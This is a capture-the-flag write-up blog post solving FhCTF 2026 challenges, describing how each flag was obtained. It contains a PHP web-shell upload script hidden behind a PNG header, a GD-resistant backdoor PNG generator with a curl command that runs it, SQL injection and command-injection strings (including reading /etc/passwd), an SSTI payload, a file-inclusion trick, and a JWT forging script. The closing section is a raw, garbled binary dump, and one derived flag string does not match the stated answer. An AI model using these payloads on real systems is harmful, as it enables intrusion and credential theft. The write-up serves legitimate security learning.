---
title: FhCTF 11401
categories:
  - Tech Sharing
tags:
  - Security
---
Rank 1!!! But all I can say is I'm done for



```
2026 FhCTF / Team CTF
01.01 – 01.05

Group - --------------------------Open group order for McDonald's, comment +1 below--------------------------
Final — Rank 1（Top 1）
```


## Misc

### Sanity Check
![image](/assets/blog/originals/FhCTF/1.webp)
```
And we'll see how rewards are handed out.

    FhCTF{S3n1ty_Ch3ck1ng....😝}

Thanks to ISIP.HS for supporting and sponsoring this event.
```

### Christmas Tree
A classic Huffman coding challenge

```python showLineNumbers
import json

with open('encoded_gift.txt', 'r') as f:
    encoded = f.read().strip()

with open('huffman_tree.json', 'r') as f:
    huffman_tree = json.load(f)
    
def decode_huffman(encoded_data, tree):
    decoded = []
    current = tree

    for bit in encoded_data:
        current = current[bit]

        if isinstance(current, str):
            decoded.append(current)
            current = tree

    return ''.join(decoded)

decoded_message = decode_huffman(encoded, huffman_tree)
print(f"Decoded message: {decoded_message}")

```

```
FhCTF{Hoffman_is_a_great_Christmas_tree}
```
**One nitpick: the name is "Huffman" coding, not "Hoffman"**

### The Hacker's Password Recipe

Convert the value of each ingredient into an ASCII character:

```
125 → }
110 → n
117 → u
102 → f
95 → _
115 → s
105 → i
95 → _
103 → g
110 → n
105 → i
107 → k
111 → o
111 → o
99 → c
123 → {
70 → F
84 → T
67 → C
104 → h
70 → F
```

```
FhCTF{cooking_is_fun}
```

### Joke Master
**Congratulations, this one has been voted the lamest challenge**
~~I just typed in a single ?~~
![image](/assets/blog/originals/FhCTF/2.webp)

```
FhCTF{thisi_Prompt_Injection}
```





### Image Sharing Gallery
As soon as we get in, we can see that this interface only allows PNG uploads
![image](/assets/blog/originals/FhCTF/3.webp)
I noticed that PNG has a fixed 8-byte header, so we can append PHP code after the header
```
png_header = (
    b'\x89\x50\x4E\x47\x0D\x0A\x1A\x0A\x00\x00\x00\x0D\x49\x48\x44\x52'
    b'\x00\x00\x00\x01\x00\x00\x00\x01\x08\x06\x00\x00\x00\x1F\x15\xC4'
    b'\x89\x00\x00\x00\x0A\x49\x44\x41\x54\x78\x9C\x63\x00\x01\x00\x00'
    b'\x05\x00\x01\x0D\x0A\x2D\xB4\x00\x00\x00\x00\x49\x45\x4E\x44\xAE'
    b'\x42\x60\x82'
)
```
Build the PHP payload: try several ways of reading command output
```php

php_code = b'\n\n<pre>__START__\n<?php system("env || printenv"); ?>\n__END__</pre>\n'

file_content = png_header + php_code

print(f"[*] Uploading payload to {UPLOAD_URL}...")

try:
    files = {'fileToUpload': (FILENAME, file_content, 'image/png')}
    data = {'submit': 'Upload Image'}
    
    r = requests.post(UPLOAD_URL, files=files, data=data, timeout=10)
    
    if "has been uploaded" in r.text:
        print(f"[+] Upload ful!")
    else:
        print("[-] Upload failed.")
        print(f"Status Code: {r.status_code}")
        print("Response Snippet:", r.text[:300])
        sys.exit()

    exploit_url = TARGET_URL + "uploads/" + FILENAME
    print(f"[*] Executing payload at {exploit_url}...")
    
    r_exec = requests.get(exploit_url, timeout=10)
    
    if r_exec.status_code == 404:
        print("[-] Error: 404 Not Found.")
        print("    The file might have been deleted by cleanup scripts or the upload path is different.")
        sys.exit()

    content = r_exec.text


    flag_match = re.search(r'(FhCTF\{.*?\})', content)
    
    if flag_match:
        print(f"\n[] Flag found:\n{flag_match.group(1)}\n")
    else:
        start = content.find("__START__")
        end = content.find("__END__")
        if start != -1 and end != -1:
            output = content[start+9:end].strip()
            print("\n[+] Command Output (env):")
            print(output)
            if "flag" in output.lower():
                print("\n[!] 'flag' keyword found in output, please check manually above.")
        else:
            print("\n[-] Flag pattern not found automatically.")
            print("Raw response preview (check manually):")
            print(content[:500])

except requests.exceptions.ConnectionError:
    print(f"\n[-] Connection Error: Could not connect to {TARGET_URL}")
    print("    Please check if the CTF instance is still running or if the URL has changed.")
except Exception as e:
    print(f"\n[-] An error occurred: {e}")
```
```powershell
PS C:\Users\09801\Downloads\gallery> & C:/Users/09801/AppData/Local/Microsoft/WindowsApps/python3.13.exe c:/Users/09801/Downloads/gallery/test.py 
[*] Target set to: http://8608faf0.fhctf.systems/
[*] Uploading payload to http://8608faf0.fhctf.systems/upload.php...
[+] Upload ful!
[*] Executing payload at http://8608faf0.fhctf.systems/uploads/avatar.php...

[] Flag found:
FhCTF{png_format?Cannot_stop_php!}

PS C:\Users\09801\Downloads\gallery> 
```
```
FhCTF{png_format?Cannot_stop_php!}
```

### Image Sharing Gallery Revenge
![image](/assets/blog/originals/FhCTF/3.webp)
Goal: line 14 of the Dockerfile shows that the flag is stored in an environment variable: ENV flag="FhCTF{fake_flag}". So our goal is to execute PHP code that reads the environment variable (for example with `getenv('flag')` or `$_ENV`).

Vulnerability entry point: upload.php handles the upload.

Checks: it checks whether the file is a PNG (exif_imagetype) and tries to load it with GD (imagecreatefrompng). This blocks simply "changing the file extension" or "appending PHP code to the end of the file".

Sanitization: the key part is line 49, `imagepng($img, $target_file)`. This redraws the image and saves it. With an ordinary web shell (for example `<?php system(...) ?>` appended to the end of an image), the appended code is discarded after this step and only the pure image data remains.

Filename vulnerability: line 7, $target_file = $target_dir . basename($_FILES["fileToUpload"]["name"]);. The server uses the filename and extension you uploaded as they are. If you upload shell.php, it gets saved as uploads/shell.php.

2. Strategy
We need to use the "PHP GD Bypass" technique. We need to craft a special PNG image so that after it is read by imagecreatefrompng and recompressed and written out by imagepng, the new image data stream still contains PHP code.

This is usually done by manipulating the PNG's IDAT chunk (pixel data). When these pixels go through the compression algorithm, they happen to form a string like `<?=$_GET[0]($_POST[1]);?>`.

3. Attack Steps (Step-by-Step)
Step 1: Generate the payload
You need a script to generate this kind of "sanitization-resistant" PNG. Below is a commonly used generator script (based on the IDAT/PLTE bypass technique from foreign researchers).

Save the following code as gen_payload.php and run it with PHP on your own computer:

```php

<?php
                                                                                                        ?>

$p = array(0xa3, 0x9f, 0x67, 0xf7, 0x0e, 0x93, 0x1b, 0x23,
           0xbe, 0x2c, 0x8a, 0xd0, 0x80, 0xf9, 0xe1, 0xae,
           0x22, 0xf6, 0xd9, 0x43, 0x5d, 0xfb, 0xae, 0xcc,
           0x5a, 0x01, 0xdc, 0x5a, 0x01, 0xdc, 0xa3, 0x9f,
           0x67, 0xa5, 0xbe, 0x5f, 0x76, 0x74, 0x5a, 0x4c,
           0xa1, 0x3f, 0x7a, 0xbf, 0x30, 0x6b, 0x88, 0x2d,
           0x60, 0x65, 0x7d, 0x52, 0x9d, 0xad, 0x88, 0xa1,
           0x66, 0x44, 0x50, 0x33);

$img = imagecreatetruecolor(32, 32);

for ($y = 0; $y < sizeof($p); $y += 3) {
   $r = $p[$y];
   $g = $p[$y+1];
   $b = $p[$y+2];
   $color = imagecolorallocate($img, $r, $g, $b);
   imagesetpixel($img, round($y / 3), 0, $color);
}

imagepng($img, 'payload.webp');
echo "Payload generated: payload.webp\n";
?>
After running it you get payload.webp. The property of this image is that even after going through imagecreatefrompng and then imagepng, its hex data still contains a PHP backdoor.
```
Step 2: Prepare the attack file
Rename the generated payload.webp to shell.php.

The server checks the content: it is a valid PNG (passes).

The server saves the file: it is saved as .php (because our filename is .php).

The server sanitizes it: thanks to how the payload is constructed, the PHP code is still present after sanitization.

Step 3: Upload and execute
Go back to the challenge page and upload shell.php.



Because our payload is `<?=$_GET[0];?>`, we can pass in commands through the GET parameter.
```text
curl.exe "http://b1baf89e.fhctf.systems/uploads/shell.php?0=system" -d "1=env" --output - | Select-String "FhCTF"```

```
FhCTF{But_I_CAN_WRITE_PHP_IN_IDAT_CHUNK}
```


### Python Compile

When the code has an error it shows `Syntax Error`, which means the file is still read while handling the error.
So we can guess this might be an `LFI` challenge.

Enter any Python code that causes a syntax error into the code input box and submit it. The page shows `Syntax Error`, and the error message contains "Line N" along with an echo of that line's content.

From the error we can infer that when rendering `Syntax Error`, the backend reads the corresponding line from the source file by line number, and the file to read comes from the user's `filename`. This creates a local file inclusion (LFI) risk.

To verify with a PoC, change the `filename` in the request to a system path (such as `/proc/self/environ`) while keeping the code syntactically broken, and see whether the error message displays that file's content.

To make the error appear on line 1, set the code content to a single "(". The backend will then try to read line 1 of `filename` and show it in the error.

```python
monaco.editor.getModels()[0].setValue("(");
```
```python
document.querySelector('input[name="filename"]').value = '/proc/self/environ';
```
```python
document.getElementById('compileForm').submit();
```

In the error we can see the output of `/proc/self/environ`, which gives us the environment variables including `FLAG=`.

And finally we can get the flag
```
FhCTF{N0t_s4f3_t0_ou7put_th3_err0r_m5g}
```


## Survey
### Survey
![image](/assets/blog/originals/FhCTF/4.webp)
```
FhCTF{Th4nk_y0u_f0r_y0ur_f33db4ck_7hCTF}
```
## Web
### INTERNAL LOGIN
![image](/assets/blog/originals/FhCTF/5.webp)

Client-side SQL injection simulation. Enter the following in the Username field:

- ' or 1=1--
- ' OR '1'='1
- admin' or 1=1--
- ' || 1=1--
- anything' or 'a'='a

```
FhCTF{SQL_1nj_42_}
```

### Web Robots
robots.txt, yes, just robots.txt
![image](/assets/blog/originals/FhCTF/6.webp)

You can see
```
User-Agent *

Disallow /secret
```

So let's just go to /secret and take a look

![image](/assets/blog/originals/FhCTF/7.webp)

After going to /secret it redirects to /secret/index.html, so it's clear that the previous step was a directory

![image](/assets/blog/originals/FhCTF/8.webp)

![image](/assets/blog/originals/FhCTF/9.webp)

```
FhCTF{r0b075_4r3_n0t_v15ible_in_tx7}
```

### Doors Open

![image](/assets/blog/originals/FhCTF/10.webp)

Again, start with robots.txt

![image](/assets/blog/originals/FhCTF/11.webp)

Then let's go into /doors and see

![image](/assets/blog/originals/FhCTF/12.webp)

Clicking in here goes straight to /door/1, so I started running 0~10000 with Burp, and none of them worked.
Seeing more and more people solve it, I figured it couldn't be that hard, so I wondered whether it might be negative numbers....

![image](/assets/blog/originals/FhCTF/13.webp)

### The Visual Blind Spot


Calculate the correct RGB key
```javascript
const _base = parseInt("32", 16); // "32" (hexadecimal) = 50 (decimal)

const _kMap = { 
    x: _base << 1,  // 50 << 1 = 100
    y: _base,       // 50
    z: _base << 2   // 50 << 2 = 200
};
```
Correct RGB values:
```
R = 100

G = 50

B = 200
```
Decrypt the sys-config data
data-params contains the encrypted data:

```text
249|351|240|291|249|408|288|387|369|192|330|366|324|240|186|375|351|192|375|414
```
Decryption formula: charCode = (n / 3) - 13

```
FhCTF{Stn3am_C1ph3p}
```


### SYSTEM ROOT SHELL

![image](/assets/blog/originals/FhCTF/14.webp)


Found in the script tag

```
javascript
const _obs = [82, 67, 69, 95, 83, 117, 99, 99, 101, 115, 115, 95, 118, 51]; 
const _h = [70, 104, 67, 84, 70, 123]; 
const isInject = /[;&|]/.test(cmd);
```

Convert the ASCII code arrays to characters
```
_h → "FhCTF{"

_obs → "RCE__v3"

Finally, append "}"
```
How to trigger it
```powershell
127.0.0.1; ls

127.0.0.1 | whoami

127.0.0.1 & cat /etc/passwd
```
```
FhCTF{RCE__v3}
```

### Welcome to Cybersecurity Jungle
![image](/assets/blog/originals/FhCTF/15.webp)
When you first get in you see the screen above. Looking at the HTML source, I noticed the title tag contains a line of Japanese
```
言語（げんご）を変（か）えても、プログラミングの本質（ほんしつ）は変（か）わらない。
```
which means "Even if you change the language, the essence of programming doesn't change"

The key to the challenge is setting the right Cookie
```
Cookie name (Base64 encoded): aXNGbGFnU2hvdzJ1
```
Decoded:  `isFlagShow2u`
```
Cookie value (Base64 encoded): 44Go44GF44KL44O8
```
Decoded: `とぅるー (Japanese for "true")`

Next, go to Application, change the cookie value, and refresh

![image](/assets/blog/originals/FhCTF/16.webp)

```
FhCTF{Th3_e553nc3_of_pr0gramm1n6_is_ind3p3nden7_of_the_languag3_u53d}
```

### Templating Danger

An SSTI challenge

Bypass method:
```python
if "\\u" in val:
    normalize_val = val.encode("utf-8").decode('unicode_escape')
    context[context_key] = Template(normalize_val).render()
```
When the input contains \u, the system performs Unicode decoding, and after filtering it renders the content directly with Jinja2's Template().render(). This lets us bypass the bracket filter using Unicode encoding.

Payload:
```python
\u007b\u007bcycler.__init__.__globals__.os.environ['FLAG']\u007d\u007d
```
![image](/assets/blog/originals/FhCTF/17.webp)
```
FhCTF{T3mpl371ng_n33d_t0_b3_m0r3_c4r3full🥹}
```

### Documents
As usual, look at the source first and find the hidden characters
![image](/assets/blog/originals/FhCTF/18.webp)
- "The HTTP Header tells you everything"

Checking the HTTP headers, we find: powerby: FastAPI
FastAPI usually has an /openapi.json endpoint
![image](/assets/blog/originals/FhCTF/19.webp)
We can see that the /flag.html endpoint needs a Referer header, so we need to forge it

```powershell
Invoke-WebRequest -Uri "http://9f1604e5.fhctf.systems/flag.html" `
    -Headers @{"Referer"="https://localhost.app:8000/index.html"} `
    -UseBasicParsing | Select-Object -ExpandProperty Content
```

![image](/assets/blog/originals/FhCTF/20.webp)
```
FhCTF{URL_encod3d_m337_p47h_d15cl0sure😱😱}
```

### LOG ACCESS
![image](/assets/blog/originals/FhCTF/21.webp)

This challenge provides a "secure log reader" which claims it can detect and block all Path Traversal attacks. The challenge explicitly hints that this tool has no backend at all, and all the checks seem to happen in the browser.

```javascript
const check1 = input.split('.').length > 3;
const check2 = input.toLowerCase().indexOf('flag') !== -1;

if (check1 && check2) {
    const final = _h + "{" + _c1 + _c3 + "_" + _c2 + "}";
    output.innerText = "ACCESS_GRANTED:\n" + final;
}
```
The validation conditions are very clear:

- check1: the input must contain more than 3 dots (. characters)
- check2: the input must contain the string "flag" (case-insensitive)

Obfuscated string decoding
The JavaScript uses several obfuscated variables:

```javascript
const _h = [70, 104, 67, 84, 70].map(c => String.fromCharCode(c)).join('');
// ASCII decode: FhCTF

const _c1 = "\x50\x61\x74\x68\x5f";
// Hex decode: Path_

const _c2 = (21337 >> 4).toString(16);
// Bit operation: 21337 >> 4 = 1333, converted to hex = 535

const _c3 = "\x54\x72\x34\x76";
// Hex decode: Tr4v
```
Putting it together
```
FhCTF{Path_Tr4v_535}
```

### Pathway-leak
Open the challenge site and look at the file manager interface and the page source.
![image](/assets/blog/originals/FhCTF/22.webp)

In the `<script>` block we find that file loading calls:

```javascript
const TENANT = 'guest_user';
const url = `/api/assets/${TENANT}/${filename}`;
```
The file list provided separately by the challenge shows that the server also has:
```
secret_admin/flag.txt (38B)
```
We infer that the backend API probably doesn't check whether the current user really belongs to that tenant, so we directly try a cross-tenant request:

```bash
curl http://71c21714.fhctf.systems/api/assets/secret_admin/flag.txt
```

The server responds with HTTP 200, and the content is:
```
FhCTF{p4th_tr4v3rs4l_w3_w4n7_t0_av01d}
```

### KID
After entering the challenge page, first open the browser's "Inspect Element / Developer Tools". In the source and the console/log area you can see a few debug messages that directly leak the backend's verification logic:

- Key path debug:
  ```text
  [DEBUG] Fetching key from: /app/keys/default.pem
  ```
  This means the server reads the key from the file system according to the `kid` (Key ID) in the JWT header, for example `kid = "default.pem"` maps to `/app/keys/default.pem`.

- Dangerous compatibility mode:
  ```text
  [DEBUG] HS256 Compatibility Mode: Enabled
  ```
  This means that when verifying a JWT the server supports both asymmetric (RS256) and symmetric (HS256) modes, and the implementation carries an algorithm confusion risk.

- Current privileges: the page shows the logged-in identity as `guest`, so obviously the goal is to forge a token and get `admin` privileges.

Next, take the JWT out of the Cookie (for example `access_token`) and drop it into jwt.io to inspect it. You get a structure like this:

- Header:
  ```json
  {
    "alg": "RS256",
    "kid": "default.pem",
    "typ": "JWT"
  }
  ```
- Payload:
  ```json
  {
    "role": "guest",
    "iat": 1704350000
  }
  ```

This is enough to tell that the server reads a file according to `kid` and uses its content as the key to verify the JWT.

- Vulnerability analysis

This challenge combines two common mistakes: **Directory Traversal** + **JWT Algorithm Confusion**.

- Directory Traversal

    The backend implementation is roughly like this:

    ```python
    kid = header["kid"]
    key_path = "/app/keys/" + kid
    key_data = open(key_path, "rb").read()
    ```

    If `kid` doesn't filter `../`, an attacker can pass in something like:

    ```text
    ../../../../../../dev/null
    ```

    This makes the path the server actually opens become `/dev/null` instead of the expected `/app/keys/default.pem`.  
    Although we can't see the file content, the server loads it "by itself" for us and uses it as the key, and that is the point we exploit.

- JWT Algorithm Confusion

    The intended design should be:

    - Using `RS256`:  
      - Use an asymmetric key (private key signs, public key verifies).
      - The `.pem` should be treated as a "public key" and only used to verify the signature.

    But the server now supports `HS256 Compatibility Mode`, implemented something like this:

    ```python
    if header["alg"] == "RS256":
        # verify with the public key (pem)
    elif header["alg"] == "HS256":
        # still reads the same pem file, but treats the whole content as the HMAC secret
    ```

    The result is:

    - When `alg = HS256`, the server uses the "pem file content, which was originally a public key" as a symmetric key (secret) to verify the HMAC.
    - As long as the attacker "knows" this secret, they can sign tokens themselves outside.

    The problem is that we don't know the content of `default.pem`, so we can't use it directly; but directory traversal lets us choose "another file" to serve as the secret.

- Attack approach

    Key idea:

    1. Find a system file whose content is "known" and let the server read it in as the HMAC secret.
    2. On Linux, the content of `/dev/null` is empty, so we can expect that:
       - the program reading `/dev/null` ⇒ gets the empty string `""`.
    3. As long as we use the "empty string" as the secret locally, we can produce an HS256 signature identical to the server's.
    4. Then change `role` in the payload to `admin`, and we can forge an admin token that the server accepts.

    So the attack steps are:

    - In the JWT header:
      - change `alg` to `HS256`
      - change `kid` to `../../../../../../dev/null`
    - Sign with HMAC-SHA256 using `key = ""` (empty string) to produce a new token.
    - Change `role` in the payload to `admin`, and even `user` to `admin`, to escalate privileges.


- Writing the exploit (forging the JWT)

    Below we use Python + PyJWT to generate the forged token:

    ```python
    import jwt

    # 1. Malicious header: directory traversal pointing to /dev/null, switch to HS256
    headers = {
        "kid": "../../../../../../dev/null",
        "alg": "HS256",
        "typ": "JWT"
    }

    # 2. Malicious payload: just change the role to admin
    payload = {
        "role": "admin",
        "user": "admin",
        "iat": 1704355555
    }

    # 3. Signature: the key is an empty string, matching what the server gets from reading /dev/null
    forged_token = jwt.encode(
        payload,
        key="",
        algorithm="HS256",
        headers=headers
    )

    print("Forged token:\n", forged_token)
    ```

    Steps:

    1. Get the legitimate JWT from the original Cookie and confirm the field names (for example `role`, `user`, etc.).
    2. Run the script to get a new `forged_token` string.
    3. In the browser:
       - F12 → Application → Cookies.
       - Find the Cookie that originally stored the JWT (for example `access_token`).
       - Replace its whole value with `forged_token`.
    4. Refresh the page.

    If the backend is implemented as the challenge describes, the server will:

    - See `alg = HS256` → verify in HMAC mode.
    - See `kid = ../../../../../../dev/null` → read `/dev/null` as the secret (empty string).
    - Verify the HMAC signature with the empty string. Since we also signed with the empty string locally, verification passes.
    - See `role = admin` in the payload, and so treat us as an administrator.
![image](/assets/blog/originals/FhCTF/23.webp)
![image](/assets/blog/originals/FhCTF/24.webp)

```
FhCTF{Th3_k1d_u53d_JWT_t0_tr4v3rs3_p4th5}
```

### Something You Put Into

Looking at `main.py`, we can see the flag is taken from the system settings:
```python
FLAG = ChallSettings().flag
```
Confirm that `ChallSettings()` reads the Flag from an env variable.

Checking the Docker YAML config, we find the Flag exists in plain text in the environment variable settings.

```
FhCTF{🐷B3_c4r3ful_y0ur_SQL_synt4x🐷}
```


## Reverse
### Simple Script Reader
- First look at the PY: starting from line 2, it skips the Flag
![image](/assets/blog/originals/FhCTF/25.webp)
- User input can modify any position in the list
![image](/assets/blog/originals/FhCTF/26.webp)
- The JUMP instruction can change the instruction pointer to any index
![image](/assets/blog/originals/FhCTF/27.webp)
So actually we can just enter "JUMP 0"
![image](/assets/blog/originals/FhCTF/28.webp)
```
FhCTF{f1l3_10_and_jumb_m4st3r}
```

### OBF
First look at the code, which uses a lot of obfuscation techniques:

- Single-letter variable names (K, H, G, J, C, etc.)
- Simplified built-in functions (A=enumerate, E=chr, F=ord)
- State machine design (using dictionaries and pointers)
- Magic numbers and strings

The code implements a state machine that executes in the following order:

```text
State 1: XOR 66 decode
  Data: [58,34,118,...,34]
  Result: '|`0|`.T1W0.`,`k`'
  
State 5: String reversal
  Data: 'wEGLxxnj0nbU2fsm'
  Reversed: 'msfU2bn0jnxxLGEw'
  
State 2: Base64 decode
  Data: 'WEVBVldCWkM1UVBWQktHeA=='
  Decoded: 'XEAVWBZC5QPVBKHX'
  
State 3: Character minus 5
  Data: 'GFVzRJI9IctWCFa['
  Result: 'BAQuMED4D^oR>A\V'
  
State 4: Verification complete
  Check key length >= 64 ✓
  Full key (64 characters)
```
```text
|`0|`.T1W0.`,`k`BAQuMED4D^oR>A\VXEAVWBZC5QP...
```
This key is assembled from 4 parts:

- XOR with 66: |0|.T1W0.,`k` (16 characters)
- Character - 5: BAQuMED4D^oR>A\V (16 characters)
- Base64 decode: XEAVWBZC5QPVBKHX (16 characters)
- String reversal: msfU2bn0jnxxLGEw (16 characters)

Decryption process
Given encrypted output:

```text
3e08772c224960093145070318575a0e741e050c7a2d745a1b6f5a0d5834322b
```
Decrypt with XOR using the key:

```python
flag = ''.join([chr(int(hex_pair, 16) ^ ord(key[i % 64]))
               for i, hex_pair in enumerate(hex_pairs)])
```
```
FhCTF{P0lym0rph1c_Crypt0}
```

### The Lock

Static analysis with IDA
#### Main function (main) logic
After decompiling with IDA Pro, we can see the flow of the main function is as follows:
Format check (check_header): checks that the input starts with FhCTF{ and ends with }.
Core verification (check_password): this is the most important function; if its return value is true, the Flag is correct.
#### Analysis of the verification function (check_password)
Entering the check_password function, we can observe the following key points:
String handling: the program uses substr to extract the content inside the braces.
Length restriction: the content must be exactly 26 characters long.
Key data:
v6 (key array): [85, 51, 102, 17]
v7 (target value array): [7, 2, 20, 40, 47, 74, 97, 92, 32, 111, 21, 54, 83, 26, 113, 129, 132, 127, 37, 116, 140, 106, 101, 126, 87, 54]
Algorithm formula:
$$v7[i] = (v6[i \pmod 4] \oplus \text{input}[i]) + 2 \times i$$






#### Algorithm restoration and reversal
To get the original input, we need to rearrange the formula above and solve for $\text{input}[i]$:
First undo the additive offset: $X = v7[i] - 2 \times i$
Then undo the XOR operation: $\text{input}[i] = X \oplus v6[i \pmod 4]$
Automated decryption script (Python)
To get the result quickly, we write the following script:
```python
target = [7, 2, 20, 40, 47, 74, 97, 92, 32, 111, 21, 54, 83, 26, 113, 129, 132, 127, 37, 116, 140, 106, 101, 126, 87, 54]
key = [85, 51, 102, 17]

flag_content = ""
for i in range(len(target)):
    # Reverse formula: (v7[i] - 2*i) XOR v6[i%4]
    char_code = (target[i] - 2 * i) ^ key[i % 4]
    flag_content += chr(char_code)

print(f"Flag: FhCTF{{{flag_content}}}")
```

#### Final result
After running the script, the string inside the braces is J3v3rs3_Eng1n33r1ng_1sOar7.
Flag content analysis: this string is the Leet Speak form of "Reverse Engineering Is Art".

Final answer:
```
FhCTF{R3v3rs3_Eng1n33r1ng_1s_Ar7}
```

### The Broken Decoder
Two files are given
![{EFEA1592-5D42-4F42-A2D1-A2F66BD88A55}](/assets/blog/originals/FhCTF/a.webp)
Inside encrypted_flag there is
![{58654F7F-3F17-4FA5-AEAC-649927D2FA73}](/assets/blog/originals/FhCTF/b.webp)
Inside decrypt there is
```
ELF          >          @       ?          @ 8 
 @         @       @       @       ?      ?                                                                                        ?      ?                                        !       !                                                                     X-      X=      X=      ?      @                   h-      h=      h=                                 8      8      8      0       0                    h      h      h      D       D              S廞d   8      8      8      0       0              P廞d   d       d       d       \       \              Q廞d                                                  R廞d   X-      X=      X=      ?      ?             /lib64/ld-linux-x86-64.so.2               GNU   ?           ?                   GNU e諲p6N)L？         GNU                                 ?!            胗姲r?%mC慝驧?C                        {                     d                      ?                     ?                      ?                     ?                      d                     u                     ?                     ?                      ^                     F                                                                    ,                       ?                     ?  "                   ?     `A            ?     B              "  ?      ?       T    @@             __gmon_start__ _ITM_deregisterTMCloneTable _ITM_registerTMCloneTable _ZSt17__istream_extractRSiPcl _ZSt4endlIcSt11char_traitsIcEERSt13basic_ostreamIT_T0_ES6_ _ZSt3cin _ZNSolsEPFRSoS_E _ZSt4cerr _ZSt21ios_base_library_initv _ZStlsISt11char_traitsIcEERSt13basic_ostreamIcT_ES5_PKc _ZStrsIcSt11char_traitsIcEERSt13basic_istreamIT_T0_ES6_PS3_ _ZSt4cout fgets __stack_chk_fail fopen strlen __isoc23_strtol __libc_start_main __cxa_finalize fclose fputc libstdc++.so.6 libc.so.6 GLIBCXX_3.4.29 GLIBCXX_3.4.32 GLIBCXX_3.4 GLIBC_2.38 GLIBC_2.4 GLIBC_2.34 GLIBC_2.2.5                                ?     @   y?    ?     B?   ?     t)?   ?        ?         ??        ii
        ??        ui	   #      X=             `      `=                    @             @      ?                    ?                    ?                    ?         
           ?                    ?                    @@                    `A                    B                    ?                     ?                     ?                     ?                     ?                      ?                     ?          	           ?                     ?                     ?                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                             ?H??  Ht粀?     5J/  %L/  @ ?    殪f   橏f   樲f   斢f   憸f   ?f   ?f    廨f   嶵f	   嬙f?%?  fD  ??%?  fD  ??%?  fD  ??%?  fD  ??%~.  fD  ??%v.  fD  ??%n.  fD  ??%f.  fD  ??%^.  fD  ??%V.  fD  ??%N.  fD  ??檌^HH癚TE1?亍??  ;.  灀.?     H?Y.  H?R.  H9黂H?.  Ht	?    ?    H?).  H?".  H)H鍔?H霞H韆毤tH??  Ht趒D  ?    ??=e1   u+UH??   HtH??  ??鋄?=1  ]? ?    ?w?HH轣? i鴦N艷90  %H?H? ]鏤HH駍E?    ??釓?)?禧?? 壁?E?H?? u?E鏤H?E?貸?E?輾???貸   +E?輾??礑鏤HH H輤輤霂?H齴H轣H輤陊  H?H? t,H轣H輤?? <
t妲轣H輤?? <
t?卍?HHP  dH?%(   H?隨?[  HH??  H??H?蹥HH??  H噮  H?:  HH?[,  H??H?蹧HH?b-  H駉  H?蹥H?  HH??H?瞰H瞰 u5H??  HH??.  H閫?H??  HH韏??   嬐  H?瞰H?媻?   H駗?HtH?瞰H銶??   ?  H?媻H鋃?H?瞰H?膣?   H??Ht ?膣 H?膣H??H?瞰H??H?蹧H?9  HH??H?H u5H?  HH?I-  H鞊?H??  HH餈??   嶧  H?膣H???渾f?渮  ?軷 H?媻H遯?H?唅H?軾    濎   H?媻H?軾H?? ?渮H?軾H?媻?缿H?渮?   ?    H鋓??欲?欲?荻?欲?   駏??欲H?渾H???H純H錘 錘 鎂)?????壺0??荻?渾???欲H?H韐?H?軾H?軾H;??H?H輘??    H鷣H+%(   t遰?卍?HH H輤詡?H轣轣詡輤H鄫?H駓?   ?H?                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 Input Filename:  Output Filename:  r Error opening input file. w Error opening output file.  ;X   
   潘?   l??   |??   ?t   ??   7?  |?$  梃D   ?d  n??         zR x ?        &    D     $   4   (??    FJw ?9*3$"       \   堆              t   剁?              ?   ?2    E?C
i       ?   +?E    E?C
|       ?   P?5    E?C
l       ?   e?o    E?C
f        渤N   E?C
E     ,  碠?    E?C
v                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    `                    ?             ?                    
                    X=                           `=                    蘥o    ?             ?             ?      
       /                                          h?             ?                             
              ?                    	                            ?o          ?o    X      o           ?o    (      ?o                                                                                           h=                      0      @      P      `      p            ?      ?      ?      ?                                                              @      GCC: (Ubuntu 13.3.0-6ubuntu2~24.04) 13.3.0                                  ?                	     ?                  ?                     ?                    ?              3                    I                  U     `=              |     `              ?     X=              ?    ?                ?     `              ?     a                  b                  ?                L    "                   ?                Z     d               m    h=              v    h?              ?  "  ?      ?       ?    @              ?      @              ?                   ?  "                   ?                         ?      N                           X   @              e          o       y                                      ?          &       ?    ?      5       ?                     ?                                          "    i      2       3                     N                  T   @              `                     r                     ?    @@            ?    ?      E       ?     @              ?                  ?    @@              ?                     ?                     
                     7                      S    `A            h                      w                      ?    B            ?                      Scrt1.o __abi_tag crtstuff.c deregister_tm_clones __do_global_dtors_aux completed.0 __do_global_dtors_aux_fini_array_entry frame_dummy __frame_dummy_init_array_entry decrypt.cpp _ZNSt8__detail30__integer_to_chars_is_unsignedIjEE _ZNSt8__detail30__integer_to_chars_is_unsignedImEE _ZNSt8__detail30__integer_to_chars_is_unsignedIyEE __FRAME_END__ __GNU_EH_FRAME_HDR _DYNAMIC _GLOBAL_OFFSET_TABLE_ _ZStrsIcSt11char_traitsIcEERSt13basic_istreamIT_T0_ES6_PS3_ _edata _IO_stdin_used __cxa_finalize@GLIBC_2.2.5 strlen@GLIBC_2.2.5 main _ZSt4endlIcSt11char_traitsIcEERSt13basic_ostreamIT_T0_ES6_@GLIBCXX_3.4 __dso_handle _Z13removeNewlinePc _fini __libc_start_main@GLIBC_2.34 _Z11rotateRighthi _ZStlsISt11char_traitsIcEERSt13basic_ostreamIcT_ES5_PKc@GLIBCXX_3.4 fclose@GLIBC_2.2.5 _ZNSolsEPFRSoS_E@GLIBCXX_3.4 _Z10getNextKeyRj __stack_chk_fail@GLIBC_2.4 _init __TMC_END__ fopen@GLIBC_2.2.5 fputc@GLIBC_2.2.5 _ZSt4cout@GLIBCXX_3.4 _Z12generateSeedPKc __data_start _end __bss_start _ZSt21ios_base_library_initv@GLIBCXX_3.4.32 fgets@GLIBC_2.2.5 _ZSt17__istream_extractRSiPcl@GLIBCXX_3.4.29 _ITM_deregisterTMCloneTable _ZSt3cin@GLIBCXX_3.4 __gmon_start__ _ITM_registerTMCloneTable 